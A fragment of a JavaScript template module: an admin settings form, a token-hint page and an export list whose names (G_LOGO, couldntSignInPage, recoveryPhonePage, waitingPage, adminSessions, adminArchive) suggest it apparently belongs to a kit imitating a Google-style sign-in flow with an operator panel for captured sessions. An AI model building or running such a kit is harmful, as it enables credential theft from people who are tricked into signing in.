          <label style="margin-top:10px">Notice text</label>
          <textarea name="notice_text" rows="3">${esc(settings.notice_text || '')}</textarea>
          <button class="btn" type="submit" style="margin-top:10px">Save</button>
        </form>
      </div>`,
  });

const adminLoginHint = () =>
  adminLayout({
    section: 'queue',
    title: 'Admin token required',
    sub: 'Append ?t=YOUR_TOKEN to the URL.',
    body: '<p class="empty">Set ADMIN_TOKEN on the service and reload with it.</p>',
  });

/* ---------------------------------------------------------------- exports */

const api = {
  G_LOGO,
  GO,
  esc,
  ERRORS,
  csrfInput,
  errorBox,
  field,
  avatar,
  accountChip,
  recaptcha,
  codeBoxes,
  devPanel,
  layout,
  signInPage,
  passwordPage,
  challengePage,
  couldntSignInPage,
  successPage,
  recoveryPage,
  recoveryPhonePage,
  recoveryEmailPage,
  signupPage,
  accountPage,
  chooseAccountPage,
  noticePage,
  blockedPage,
  captchaPage,
  passkeyPage,
  errorPage,
  waitingPage,
  adminLayout,
  adminQueue,
  adminSessions,
  adminSession,
  adminAccounts,
  adminArchive,
  adminHealth,
  adminSettings,
  adminLoginHint,
};

module.exports = new Proxy(api, {
  get(target, key) {
    if (key in target) return target[key];
    if (typeof key !== 'string' || key === 'then') return undefined;
    return (data = {}) =>
      shell({
        title: key,
        csrf: data.csrf,
        inner: `<h1>${esc(key.replace(/Page$/, ''))}</h1><p class="sub">This page has no template yet.</p><div class="actions end"><a class="btn" href="/">Back to sign in</a></div>`,
      });
  },
});
